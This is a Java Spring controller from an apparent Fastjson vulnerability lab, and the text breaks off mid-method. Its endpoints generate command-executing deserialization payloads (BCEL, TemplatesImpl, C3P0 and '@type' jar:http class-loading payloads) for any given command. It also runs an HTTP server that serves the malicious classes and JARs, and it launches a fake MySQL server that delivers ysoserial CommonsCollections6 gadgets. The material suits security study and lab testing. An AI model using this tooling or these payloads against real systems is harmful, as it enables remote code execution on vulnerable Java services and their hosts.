package com.vuln.controller;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.JSONObject;
import com.vuln.config.JspLandingConfig;
import com.vuln.config.LabPaths;
import com.vuln.config.RuntimeProperties;
import com.vuln.util.C3p0PayloadBuilder;
import com.vuln.util.ClassPayloadBuilder;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;
import org.apache.catalina.Context;
import org.apache.catalina.Wrapper;
import org.springframework.web.bind.annotation.*;

import javax.annotation.PreDestroy;
import javax.servlet.http.HttpServletRequest;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Proxy;
import java.net.Socket;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardOpenOption;
import java.security.CodeSource;
import java.security.MessageDigest;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Comparator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.jar.JarEntry;
import java.util.jar.JarOutputStream;
import java.util.stream.Stream;

@RestController
@RequestMapping("/api/tools")
public class ToolController {
    private static final Logger log = LoggerFactory.getLogger(ToolController.class);

    private final LabPaths labPaths;
    private final RuntimeProperties runtimeProperties;
    /** JSONType 探针 HTTP 服务的线程池，停止时需要显式 shutdown，避免线程泄漏。 */
    private java.util.concurrent.ExecutorService jsonTypeProbeExecutor;

    public ToolController(LabPaths labPaths, RuntimeProperties runtimeProperties) {
        this.labPaths = labPaths;
        this.runtimeProperties = runtimeProperties;
    }

    private static final int MAX_COMMAND_LENGTH = 2000;
    private static final int MAX_FILE_PREVIEW_BYTES = 4096;
    private static final int MAX_HTTP_PREVIEW_BYTES = 4096;
    /** send-request 代发请求的响应预览上限（历史写法是 MAX_HTTP_PREVIEW_BYTES*4，抽出常量表达意图）。 */
    private static final int SEND_REQUEST_PREVIEW_BYTES = 16 * 1024;
    private static final int HTTP_TIMEOUT_MS = 3000;
    private static final Object MYSQL_FAKE_SERVER_LOCK = new Object();
    private static volatile Process mysqlFakeServerProcess;
    private static volatile String mysqlFakeServerMode = "";
    private static volatile String mysqlFakeServerHost = "127.0.0.1";
    private static volatile int mysqlFakeServerPort = 3306;
    private static final Object JSONTYPE_PROBE_LOCK = new Object();
    private static volatile HttpServer jsonTypeProbeServer;
    private static volatile int jsonTypeProbePort = 8000;
    private static volatile String jsonTypeProbeEntry = "probe";
    private static volatile String jsonTypeProbeClassName = "Exception";
    private static volatile String jsonTypeProbeMode = "jdk8-http";
    private static volatile String jsonTypeProbePayload = "";
    private static volatile String jsonTypeProbeCommand = "id";
    private static volatile Path jsonTypeProbeJarPath;
    private static volatile Path jsonTypeProbeClassPath;
    private static final String JSONTYPE_PROBE_HTTP_MARKER = "FASTJSON_V183_JSONTYPE_HTTP_HIT";
    private static final int MYSQL_FAKE_GADGET_MAX_BYTES = 10 * 1024 * 1024;
    private static final List<String> FILE_STATUS_ALLOWLIST = Arrays.asList(
        "poc-temp/read",
        "poc-temp/write",
        "poc-temp/jsp",
        "poc-temp/webroot"
    );

    @PostMapping(value = "/encode-command", consumes = "application/json")
    public Map<String, Object> encodeCommand(@RequestBody String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String command = json.getString("command");
            if (command == null || command.trim().isEmpty()) {
                return fail("command is required");
            }
            if (command.length() > MAX_COMMAND_LENGTH) {
                return fail("command is too long, max " + MAX_COMMAND_LENGTH + " characters");
            }

            String className = cleanClassName(json.getString("className"));
            String bcelClassName = className + "Bcel";
            String templatesClassName = className + "Templates";
            String c3p0ClassName = className + "C3p0";
            byte[] bcelBytes = ClassPayloadBuilder.buildCommandClass(bcelClassName, command);
            byte[] templatesBytes = ClassPayloadBuilder.buildCommandTranslet(templatesClassName, command);
            byte[] c3p0Bytes = ClassPayloadBuilder.buildCommandTranslet(c3p0ClassName, command);
            String base64 = Base64.getEncoder().encodeToString(templatesBytes);
            String bcel = "$$BCEL$$" + bcelEncode(bcelBytes);
            String c3p0Hex = C3p0PayloadBuilder.buildHexAsciiSerializedMap(c3p0Bytes);

            resp.put("success", true);
            resp.put("bcelClassName", bcelClassName);
            resp.put("templatesClassName", templatesClassName);
            resp.put("c3p0ClassName", c3p0ClassName);
            resp.put("command", command);
            resp.put("bcelClassBytes", bcelBytes.length);
            resp.put("templatesClassBytes", templatesBytes.length);
            resp.put("c3p0ClassBytes", c3p0Bytes.length);
            resp.put("bcel", bcel);
            resp.put("templatesBase64", base64);
            resp.put("c3p0Hex", c3p0Hex);
            resp.put("bcelPayload", bcelPayload124(bcel));
            resp.put("bcelPayload124", bcelPayload124(bcel));
            resp.put("bcelPayload147", bcelPayload147(bcel));
            resp.put("bcelPayloadHint", "Fastjson <=1.2.24 uses direct BasicDataSource; 1.2.36~1.2.47 uses Class cache bypass.");
            resp.put("templatesPayload", templatesPayload(base64));
            resp.put("c3p0Payload", C3p0PayloadBuilder.buildFastjsonPayload(c3p0Hex));
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    @PostMapping(value = "/check-class", consumes = "application/json")
    public Map<String, Object> checkClass(@RequestBody String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String className = json.getString("className");
            if (className == null || className.trim().isEmpty()) {
                return fail("className is required");
            }
            className = className.trim();
            if (!className.matches("[A-Za-z_$][A-Za-z0-9_$.]{0,180}")) {
                return fail("invalid className");
            }
            try {
                ClassLoader loader = Thread.currentThread().getContextClassLoader();
                if (loader == null) {
                    loader = ToolController.class.getClassLoader();
                }
                Class<?> clazz = Class.forName(className, false, loader);
                Package pkg = clazz.getPackage();
                CodeSource codeSource = clazz.getProtectionDomain() == null ? null : clazz.getProtectionDomain().getCodeSource();
                resp.put("success", true);
                resp.put("exists", true);
                resp.put("className", className);
                resp.put("type", clazz.isInterface() ? "interface" : (clazz.isAnnotation() ? "annotation" : "class"));
                resp.put("loadedAs", clazz.toString());
                resp.put("classLoader", clazz.getClassLoader() == null ? "bootstrap" : clazz.getClassLoader().toString());
                resp.put("codeSource", codeSource == null || codeSource.getLocation() == null ? "" : codeSource.getLocation().toString());
                resp.put("packageName", pkg == null ? "" : pkg.getName());
                resp.put("implementationTitle", pkg == null ? "" : String.valueOf(pkg.getImplementationTitle()));
                resp.put("implementationVersion", pkg == null ? "" : String.valueOf(pkg.getImplementationVersion()));
                resp.put("message", "class exists in current JVM classpath; loaded without class initialization");
            } catch (ClassNotFoundException e) {
                resp.put("success", true);
                resp.put("exists", false);
                resp.put("className", className);
                resp.put("message", "class not found in current JVM classpath");
            }
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
    @PostMapping(value = "/jsontype-probe/prepare", consumes = "application/json")
    public Map<String, Object> prepareJsonTypeProbe(@RequestBody(required = false) String body) {
        try {
            JSONObject json = parseOptionalJson(body);
            String entry = cleanJsonTypeProbeEntry(json.getString("entry"));
            String className = cleanJsonTypeProbeClassName(json.getString("className"));
            String host = cleanJsonTypeProbeHost(json.getString("host"));
            String mode = cleanJsonTypeProbeMode(json.getString("mode"));
            String command = cleanJsonTypeProbeCommand(json.getString("command"));
            int maxFd = cleanJsonTypeMaxFd(json.getInteger("maxFd"));
            Integer portValue = json.getInteger("port");
            int port = portValue == null ? 8000 : portValue;
            if (port < 1 || port > 65535) {
                return fail("invalid port");
            }
            prepareJsonTypeProbeArtifacts(host, entry, className, port, mode, command, maxFd);
            Map<String, Object> resp = buildJsonTypeProbeStatus();
            resp.put("prepared", true);
            resp.put("message", "JSONType probe class and JAR prepared");
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    @PostMapping(value = "/jsontype-probe/start", consumes = "application/json")
    public Map<String, Object> startJsonTypeProbe(@RequestBody(required = false) String body) {
        try {
            JSONObject json = parseOptionalJson(body);
            String entry = cleanJsonTypeProbeEntry(json.getString("entry"));
            String className = cleanJsonTypeProbeClassName(json.getString("className"));
            String host = cleanJsonTypeProbeHost(json.getString("host"));
            String mode = cleanJsonTypeProbeMode(json.getString("mode"));
            String command = cleanJsonTypeProbeCommand(json.getString("command"));
            int maxFd = cleanJsonTypeMaxFd(json.getInteger("maxFd"));
            Integer portValue = json.getInteger("port");
            int port = portValue == null ? 8000 : portValue;
            if (port < 1 || port > 65535) {
                return fail("invalid port");
            }
            synchronized (JSONTYPE_PROBE_LOCK) {
                if (jsonTypeProbeServer != null) {
                    prepareJsonTypeProbeArtifacts(host, entry, className, port, mode, command, maxFd);
                    Map<String, Object> resp = buildJsonTypeProbeStatus();
                    resp.put("success", true);
                    resp.put("started", false);
                    resp.put("refreshed", true);
                    resp.put("message", "JSONType probe server is already running; artifacts and payload refreshed");
                    return resp;
                }
                if (tcpOpen("127.0.0.1", port, 500)) {
                    Map<String, Object> resp = buildJsonTypeProbeStatus();
                    resp.put("success", false);
                    resp.put("started", false);
                    resp.put("running", false);
                    resp.put("open", true);
                    resp.put("message", "port is already listening but not managed by JSONType probe tool");
                    return resp;
                }
                prepareJsonTypeProbeArtifacts(host, entry, className, port, mode, command, maxFd);
                HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", port), 0);
                server.createContext("/", this::handleJsonTypeProbeRequest);
                jsonTypeProbeExecutor = Executors.newCachedThreadPool();
                server.setExecutor(jsonTypeProbeExecutor);
                server.start();
                jsonTypeProbeServer = server;
                jsonTypeProbePort = port;
                jsonTypeProbeEntry = entry;
                jsonTypeProbeClassName = className;
            }
            Map<String, Object> resp = buildJsonTypeProbeStatus();
            resp.put("success", true);
            resp.put("started", true);
            resp.put("message", "JSONType probe HTTP server started on 127.0.0.1:" + port);
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    @PostMapping(value = "/jsontype-probe/stop", consumes = "application/json")
    public Map<String, Object> stopJsonTypeProbe(@RequestBody(required = false) String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        synchronized (JSONTYPE_PROBE_LOCK) {
            if (jsonTypeProbeServer != null) {
                jsonTypeProbeServer.stop(0);
                jsonTypeProbeServer = null;
                shutdownJsonTypeExecutor();
                resp.put("stopped", true);
            } else {
                resp.put("stopped", false);
            }
        }
        resp.put("success", true);
        resp.put("running", false);
        resp.put("port", jsonTypeProbePort);
        resp.put("message", "JSONType probe server stopped");
        return resp;
    }

    private void shutdownJsonTypeExecutor() {
        java.util.concurrent.ExecutorService executor = jsonTypeProbeExecutor;
        jsonTypeProbeExecutor = null;
        if (executor != null) {
            executor.shutdownNow();
        }
    }

    /** 应用停止时回收 JSONType 探针服务与 fake MySQL 子进程，避免孤儿进程/端口泄漏。 */
    @PreDestroy
    public void shutdown() {
        synchronized (JSONTYPE_PROBE_LOCK) {
            if (jsonTypeProbeServer != null) {
                jsonTypeProbeServer.stop(0);
                jsonTypeProbeServer = null;
            }
            shutdownJsonTypeExecutor();
        }
        synchronized (MYSQL_FAKE_SERVER_LOCK) {
            if (mysqlFakeServerProcess != null && mysqlFakeServerProcess.isAlive()) {
                log.info("shutting down fake MySQL server process on {}:{}", mysqlFakeServerHost, mysqlFakeServerPort);
                try {
                    stopProcessWithinTimeout(mysqlFakeServerProcess);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
                mysqlFakeServerProcess = null;
            }
        }
    }

    @GetMapping("/jsontype-probe/status")
    public Map<String, Object> jsonTypeProbeStatusGet() {
        return buildJsonTypeProbeStatus();
    }

    @PostMapping(value = "/jsontype-probe/status", consumes = "application/json")
    public Map<String, Object> jsonTypeProbeStatusPost(@RequestBody(required = false) String body) {
        return buildJsonTypeProbeStatus();
    }

    private JSONObject parseOptionalJson(String body) {
        if (body == null || body.trim().isEmpty()) {
            return new JSONObject();
        }
        return JSON.parseObject(body);
    }

    private String cleanJsonTypeProbeEntry(String entry) {
        String value = entry == null || entry.trim().isEmpty() ? "probe" : entry.trim();
        value = value.replaceAll("[^0-9A-Za-z_$.-]", "");
        if (value.isEmpty() || value.contains("..") || value.startsWith(".") || value.endsWith(".")) {
            return "probe";
        }
        return value;
    }

    private String cleanJsonTypeProbeClassName(String className) {
        String value = className == null || className.trim().isEmpty() ? "Exception" : className.trim();
        if (!value.matches("[A-Za-z_$][A-Za-z0-9_$.]{0,160}")) {
            return "Exception";
        }
        return value;
    }

    private String cleanJsonTypeProbeHost(String host) {
        String value = host == null || host.trim().isEmpty() ? "127.0.0.1" : host.trim();
        if (!value.matches("[A-Za-z0-9_.:-]{1,180}")) {
            return "127.0.0.1";
        }
        return value;
    }

    private String cleanJsonTypeProbeMode(String mode) {
        String value = mode == null || mode.trim().isEmpty() ? "jdk8-http" : mode.trim().toLowerCase();
        if ("jdk8-http".equals(value) || "jar-http".equals(value) || "fd".equals(value)) {
            return value;
        }
        return "jdk8-http";
    }

    private String cleanJsonTypeProbeCommand(String command) {
        String value = command == null || command.trim().isEmpty() ? "id" : command.trim();
        if (value.length() > MAX_COMMAND_LENGTH || value.indexOf('\0') >= 0 || value.contains("\r") || value.contains("\n")) {
            return "id";
        }
        return value;
    }

    private int cleanJsonTypeMaxFd(Integer maxFd) {
        if (maxFd == null) {
            return 256;
        }
        return Math.max(3, Math.min(maxFd, 512));
    }

    private String jsonTypePayloadHost(String host) {
        String[] parts = host.split("\\.");
        if (parts.length == 4) {
            long n = 0;
            for (String part : parts) {
                try {
                    int x = Integer.parseInt(part);
                    if (x < 0 || x > 255) return host;
                    n = (n << 8) | x;
                } catch (Exception e) {
                    return host;
                }
            }
            return String.valueOf(n & 0xffffffffL);
        }
        return host;
    }

    private Path prepareJsonTypeProbeArtifacts(String host, String entry, String className, int port, String mode, String command, int maxFd) throws Exception {
        Path projectRoot = labPaths.root();
        Path probeDir = projectRoot.resolve("poc-temp").resolve("tools").resolve("jsontype-probe").normalize();
        Path srcDir = probeDir.resolve("src").normalize();
        Path classesDir = probeDir.resolve("classes").normalize();
        Path wwwDir = probeDir.resolve("www").normalize();
        if (!probeDir.startsWith(projectRoot)) {
            throw new SecurityException("invalid JSONType probe directory");
        }
        Files.createDirectories(srcDir);
        Files.createDirectories(classesDir);
        Files.createDirectories(wwwDir);

        String payloadHost = jsonTypePayloadHost(host);
        Files.deleteIfExists(wwwDir.resolve(entry).normalize());
        Files.deleteIfExists(wwwDir.resolve(className.replace('.', '/') + ".class").normalize());

        Path jarPath = wwwDir.resolve(entry).normalize();
        Path classPath;
        String payload;
        if ("jdk8-http".equals(mode)) {
            String simpleClass = className.contains(".") ? className.substring(className.lastIndexOf('.') + 1) : className;
            String internal = "http://" + payloadHost + ":" + port + "/" + simpleClass;
            classPath = wwwDir.resolve(simpleClass + ".class").normalize();
            if (!classPath.startsWith(wwwDir)) {
                throw new SecurityException("invalid JSONType probe class path");
            }
            Files.write(classPath, ClassPayloadBuilder.buildJsonTypeProbeClass(internal, command, true, true));
            jsonTypeProbeJarPath = null;
            payload = "{\n  \"@type\": \"http:.." + payloadHost + ":" + port + "." + simpleClass + "\"\n}";
        } else if ("jar-http".equals(mode)) {
            String simpleClass = className.contains(".") ? className.substring(className.lastIndexOf('.') + 1) : className;
            classPath = classesDir.resolve("jar-http").resolve(simpleClass + ".class").normalize();
            if (!classPath.startsWith(classesDir) || !jarPath.startsWith(wwwDir)) {
                throw new SecurityException("invalid JSONType probe jar-http path");
            }
            Files.createDirectories(classPath.getParent());
            String internal = "jar:http://" + payloadHost + ":" + port + "/" + entry + "!/" + simpleClass;
            byte[] bytes = ClassPayloadBuilder.buildJsonTypeProbeClass(internal, command, true, true);
            Files.write(classPath, bytes);
            try (JarOutputStream jar = new JarOutputStream(Files.newOutputStream(jarPath))) {
                jar.putNextEntry(new JarEntry(simpleClass + ".class"));
                jar.write(bytes);
                jar.closeEntry();
            }
            payload = "{\n  \"@type\": \"jar:http:.." + payloadHost + ":" + port + "." + entry + "!." + simpleClass + "\"\n}";
            jsonTypeProbeJarPath = jarPath;
        } else {
            String firstClass = className.contains(".") ? className.substring(className.lastIndexOf('.') + 1) : className;
            String fdClass = firstClass;
            classPath = classesDir.resolve("fd3").resolve(fdClass + ".class").normalize();
            if (!classPath.startsWith(classesDir) || !jarPath.startsWith(wwwDir)) {
                throw new SecurityException("invalid JSONType probe path");
            }
            try (JarOutputStream jar = new JarOutputStream(Files.newOutputStream(jarPath))) {
                String firstEntry = "foo/" + firstClass + ".class";
                String firstInternal = "jar:http://" + payloadHost + ":" + port + "/" + entry + "!/foo/" + firstClass;
                jar.putNextEntry(new JarEntry(firstEntry));
                jar.write(ClassPayloadBuilder.buildJsonTypeProbeClass(firstInternal, command, false, false));
                jar.closeEntry();
                for (int fd = 3; fd <= maxFd; fd++) {
                    String fdEntry = "fd" + fd + "/" + fdClass + ".class";
                    String internal = "jar:file:/proc/self/fd/" + fd + "!/fd" + fd + "/" + fdClass;
                    jar.putNextEntry(new JarEntry(fdEntry));
                    byte[] bytes = ClassPayloadBuilder.buildJsonTypeProbeClass(internal, command, true, true);
                    jar.write(bytes);
                    jar.closeEntry();
                    if (fd == 3) {
                        Files.createDirectories(classPath.getParent());
                        Files.write(classPath, bytes);
                    }
                }
            }
            payload = buildJsonTypeFdPayload(payloadHost, port, entry, firstClass, fdClass, maxFd);
            jsonTypeProbeJarPath = jarPath;
        }

        Path sourcePath = srcDir.resolve("generated.txt").normalize();
        if (sourcePath.startsWith(srcDir)) {
            Files.createDirectories(sourcePath.getParent());
            String sourceNote = "mode=" + mode + "\nhost=" + host + "\npayloadHost=" + payloadHost + "\nport=" + port + "\nentry=" + entry + "\nclass=" + className + "\ncommand=" + command + "\n";
            Files.write(sourcePath, sourceNote.getBytes(StandardCharsets.UTF_8));
        }

        jsonTypeProbeEntry = entry;
        jsonTypeProbeClassName = className;
        jsonTypeProbeMode = mode;
        jsonTypeProbeCommand = command;
        jsonTypeProbePayload = payload;
        jsonTypeProbePort = port;
        jsonTypeProbeClassPath = classPath;
        return "jdk8-http".equals(mode) ? classPath : jarPath;
    }

    private String buildJsonTypeFdPayload(String payloadHost, int port, String entry, String firstClass, String fdClass, int maxFd) {
        StringBuilder sb = new StringBuilder();
        sb.append("[\n");
        sb.append("  {\"@type\": \"jar:http:..").append(payloadHost).append(':').append(port).append('.').append(entry).append("!.foo.").append(firstClass).append("\"}");
        for (int fd = 3; fd <= maxFd; fd++) {
            sb.append(",\n  {\"@type\": \"jar:file:.proc.self.fd.").append(fd).append("!.fd").append(fd).append('.').append(fdClass).append("\"}");
        }
        sb.append("\n]");
        return sb.toString();
    }

    private void handleJsonTypeProbeRequest(HttpExchange exchange) {
        try {
            String path = exchange.getRequestURI().getPath();
            recordJsonTypeProbeHttpHit(path);
            String simpleClass = simpleJsonTypeClassName(jsonTypeProbeClassName);
            String classEntry = simpleClass + ".class";
            if (path.equals("/" + jsonTypeProbeEntry) || path.equals("/" + jsonTypeProbeEntry + ".jar")) {
                sendProbeBytes(exchange, jsonTypeProbeJarPath, "application/java-archive");
                return;
            }
            if (path.equals("/" + classEntry) || path.equals("/" + jsonTypeProbeEntry + "!/" + classEntry)) {
                sendProbeBytes(exchange, jsonTypeProbeClassPath, "application/java-vm");
                return;
            }
            byte[] index = ("JSONType probe server\\njar: /" + jsonTypeProbeEntry + "\\nclass: /" + classEntry + "\\n").getBytes(StandardCharsets.UTF_8);
            exchange.getResponseHeaders().set("Content-Type", "text/plain; charset=UTF-8");
            exchange.sendResponseHeaders(200, index.length);
            try (OutputStream out = exchange.getResponseBody()) {
                out.write(index);
            }
        } catch (Exception e) {
            try {
                byte[] msg = ("JSONType probe error: " + e.getClass().getSimpleName() + ": " + e.getMessage()).getBytes(StandardCharsets.UTF_8);
                exchange.sendResponseHeaders(500, msg.length);
                try (OutputStream out = exchange.getResponseBody()) {
                    out.write(msg);
                }
            } catch (Exception ignored) {
            }
        }
    }

    private void sendProbeBytes(HttpExchange exchange, Path file, String contentType) throws Exception {
        if (file == null || !Files.isRegularFile(file)) {
            byte[] msg = "JSONType probe file not prepared".getBytes(StandardCharsets.UTF_8);
            exchange.sendResponseHeaders(404, msg.length);
            try (OutputStream out = exchange.getResponseBody()) {
                out.write(msg);
            }
            return;
        }
        byte[] data = Files.readAllBytes(file);
        exchange.getResponseHeaders().set("Content-Type", contentType);
        exchange.getResponseHeaders().set("Cache-Control", "no-store");
        exchange.sendResponseHeaders(200, data.length);
        try (OutputStream out = exchange.getResponseBody()) {
            out.write(data);
        }
    }

    private void recordJsonTypeProbeHttpHit(String path) throws Exception {
        Path projectRoot = labPaths.root();
        Path hitPath = projectRoot.resolve("poc-temp").resolve("write").resolve("v183-jsontype-http-hit.txt").normalize();
        if (!hitPath.startsWith(projectRoot.resolve("poc-temp").resolve("write").normalize())) {
            throw new SecurityException("invalid JSONType hit path");
        }
        Files.createDirectories(hitPath.getParent());
        String body = JSONTYPE_PROBE_HTTP_MARKER + " path=" + path + " ts=" + Instant.now() + System.lineSeparator();
        Files.write(hitPath, body.getBytes(StandardCharsets.UTF_8), StandardOpenOption.CREATE, StandardOpenOption.APPEND);
    }

    private Map<String, Object> buildJsonTypeProbeStatus() {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            Path projectRoot = labPaths.root();
            boolean running = jsonTypeProbeServer != null;
            resp.put("success", true);
            resp.put("running", running);
            resp.put("open", tcpOpen("127.0.0.1", jsonTypeProbePort, 300));
            resp.put("mode", jsonTypeProbeMode);
            resp.put("port", jsonTypeProbePort);
            resp.put("entry", jsonTypeProbeEntry);
            resp.put("className", jsonTypeProbeClassName);
            resp.put("command", jsonTypeProbeCommand);
            resp.put("jarPath", jsonTypeProbeJarPath == null ? "" : projectRoot.relativize(jsonTypeProbeJarPath).toString().replace('\\', '/'));
            resp.put("classPath", jsonTypeProbeClassPath == null ? "" : projectRoot.relativize(jsonTypeProbeClassPath).toString().replace('\\', '/'));
            resp.put("mountUrl", ("fd".equals(jsonTypeProbeMode) || "jar-http".equals(jsonTypeProbeMode)) ? "http://127.0.0.1:" + jsonTypeProbePort + "/" + jsonTypeProbeEntry : "http://127.0.0.1:" + jsonTypeProbePort + "/" + simpleJsonTypeClassName(jsonTypeProbeClassName) + ".class");
            resp.put("payload", jsonTypeProbePayload == null || jsonTypeProbePayload.isEmpty() ? "" : jsonTypeProbePayload);
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private String simpleJsonTypeClassName(String className) {
        if (className == null || className.trim().isEmpty()) {
            return "Exception";
        }
        String value = className.trim();
        int dot = value.lastIndexOf('.');
        return dot >= 0 ? value.substring(dot + 1) : value;
    }

    @PostMapping(value = "/mysql-fake-config", consumes = "application/json")
    public Map<String, Object> mysqlFakeConfig(@RequestBody String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String username = json.getString("username");
            String ysoType = json.getString("ysoType");
            String command = json.getString("command");
            Boolean writeConfigValue = json.getBoolean("writeConfig");
            boolean writeConfig = writeConfigValue != null && writeConfigValue;

            if (username == null || username.trim().isEmpty()) {
                username = "mysql_cc6_write";
            }
            username = username.trim();
            if (!username.matches("[A-Za-z0-9_.-]{1,80}")) {
                return fail("invalid fake MySQL username");
            }

            if (ysoType == null || ysoType.trim().isEmpty()) {
                ysoType = "CommonsCollections6";
            }
            ysoType = ysoType.trim();
            if (!ysoType.matches("[A-Za-z0-9_.$-]{1,120}")) {
                return fail("invalid ysoserial payload type");
            }

            if (command == null || command.trim().isEmpty()) {
                return fail("command is required");
            }
            command = command.trim();
            if (command.length() > MAX_COMMAND_LENGTH || command.indexOf('\0') >= 0) {
                return fail("invalid command");
            }

            Path projectRoot = labPaths.root();
            Path fakeServerDir = projectRoot.resolve("poc-temp").resolve("tools").resolve("MySQL_Fake_Server").normalize();
            Path configPath = fakeServerDir.resolve("config.json").normalize();
            if (!configPath.startsWith(fakeServerDir)) {
                return fail("invalid fake MySQL config path");
            }

            JSONObject config;
            if (Files.exists(configPath)) {
                config = JSON.parseObject(new String(Files.readAllBytes(configPath), StandardCharsets.UTF_8));
            } else {
                config = new JSONObject(true);
                config.put("config", new JSONObject(true));
                config.put("fileread", new JSONObject(true));
            }

            JSONObject yso = config.getJSONObject("yso");
            if (yso == null) {
                yso = new JSONObject(true);
                config.put("yso", yso);
            }
            yso.put(username, Arrays.asList(ysoType, command));

            String configJson = JSON.toJSONString(config, true);
            if (writeConfig) {
                Files.createDirectories(fakeServerDir);
                Files.write(configPath, configJson.getBytes(StandardCharsets.UTF_8));
            }

            JSONObject snippet = new JSONObject(true);
            JSONObject snippetYso = new JSONObject(true);
            snippetYso.put(username, Arrays.asList(ysoType, command));
            snippet.put("yso", snippetYso);

            resp.put("success", true);
            resp.put("username", username);
            resp.put("ysoType", ysoType);
            resp.put("command", command);
            resp.put("wrote", writeConfig);
            resp.put("configPath", projectRoot.relativize(configPath).toString().replace('\\', '/'));
            resp.put("absoluteConfigPath", configPath.toString());
            resp.put("snippetJson", JSON.toJSONString(snippet, true));
            resp.put("configJson", configJson);
            resp.put("message", writeConfig
                ? "fake MySQL config.json updated; restart MySQL_Fake_Server/server.py to load the new payload"
                : "fake MySQL config generated; set writeConfig=true to update config.json");
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
    @PostMapping(value = "/mysql-fake-server/start", consumes = "application/json")
    public Map<String, Object> startMysqlFakeServer(@RequestBody String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = body == null || body.trim().isEmpty() ? new JSONObject() : JSON.parseObject(body);
            String host = json.getString("host");
            Integer portValue = json.getInteger("port");
            String python = json.getString("python");
            String javaBin = json.getString("java");
            String mode = json.getString("mode");
            String ysoChain = json.getString("ysoChain");
            String ysoCommand = json.getString("ysoCommand");
            String customGadgetBase64 = json.getString("customGadgetBase64");
            if (host == null || host.trim().isEmpty()) {
                host = "127.0.0.1";
            }
            host = host.trim();
            if (mode == null || mode.trim().isEmpty()) {
                mode = "java-cli";
            }
            mode = mode.trim().toLowerCase();
            if (!"java-cli".equals(mode)) {
                return fail("fake MySQL server is integrated as java-cli mode only");
            }
            int port = portValue == null ? 3306 : portValue;
            if (port < 1 || port > 65535) {
                return fail("invalid port");
            }
            if (tcpOpen(host, port, 500)) {
                boolean managed;
                synchronized (MYSQL_FAKE_SERVER_LOCK) {
                    managed = mysqlFakeServerProcess != null && mysqlFakeServerProcess.isAlive()
                        && mysqlFakeServerPort == port
                        && host.equals(mysqlFakeServerHost);
                }
                resp.put("success", managed);
                resp.put("started", false);
                resp.put("running", true);
                resp.put("open", true);
                resp.put("managed", managed);
                resp.put("mode", mode);
                resp.put("message", managed
                    ? "fake MySQL Server is already managed and listening"
                    : "port is already listening but not managed by this tool; stop the external process or choose another port");
                return resp;
            }

            synchronized (MYSQL_FAKE_SERVER_LOCK) {
                if (mysqlFakeServerProcess != null && mysqlFakeServerProcess.isAlive()) {
                    resp.put("success", true);
                    resp.put("started", false);
                    resp.put("running", true);
                    resp.put("open", false);
                    resp.put("mode", mysqlFakeServerMode);
                    resp.put("message", "fake MySQL Server process is already running; waiting for port to open");
                    return resp;
                }

                Path projectRoot = labPaths.root();
                Path fakeServerDir;
                Path logPath;
                ProcessBuilder pb;
                String commandHint;
                if ("java-cli".equals(mode)) {
                    fakeServerDir = projectRoot.resolve("poc-temp").resolve("tools").resolve("mysql-fake-server-java").normalize();
                    Path cliJar = fakeServerDir.resolve("fake-mysql-cli-0.0.4.jar").normalize();
                    if (!cliJar.startsWith(fakeServerDir) || !Files.isRegularFile(cliJar)) {
                        return fail("mysql-fake-server-java/fake-mysql-cli-0.0.4.jar not found");
                    }
                    if (javaBin == null || javaBin.trim().isEmpty()) {
                        javaBin = "java";
                    }
                    javaBin = javaBin.trim();
                    if (!javaBin.matches("[A-Za-z0-9_./\\\\:-]{1,180}")) {
                        return fail("invalid java executable");
                    }
                    logPath = fakeServerDir.resolve("mysql-fake-java.log").normalize();
                    List<String> command = new ArrayList<>();
                    command.add(javaBin);
                    command.add("-jar");
                    command.add(cliJar.getFileName().toString());
                    command.add("-p");
                    command.add(String.valueOf(port));
                    if (ysoChain != null && !ysoChain.trim().isEmpty()) {
                        if (ysoCommand == null || ysoCommand.trim().isEmpty()) {
                            return fail("yso command is required");
                        }
                        Path customGadgetPath = generateYsoserialGadget(fakeServerDir, javaBin, ysoChain.trim(), ysoCommand.trim());
                        command.add("-f");
                        command.add(customGadgetPath.getFileName().toString());
                        resp.put("ysoChain", ysoChain.trim());
                        resp.put("ysoJar", runtimeProperties.getYsoserialJar());
                        resp.put("customGadgetFile", customGadgetPath.getFileName().toString());
                    } else if (customGadgetBase64 != null && !customGadgetBase64.trim().isEmpty()) {
                        Path customGadgetPath = writeCustomGadgetBase64(fakeServerDir, customGadgetBase64.trim());
                        command.add("-f");
                        command.add(customGadgetPath.getFileName().toString());
                        resp.put("customGadgetFile", customGadgetPath.getFileName().toString());
                    }
                    pb = new ProcessBuilder(command);
                    commandHint = String.join(" ", command);
                } else {
                    fakeServerDir = projectRoot.resolve("poc-temp").resolve("tools").resolve("MySQL_Fake_Server").normalize();
                    Path serverPy = fakeServerDir.resolve("server.py").normalize();
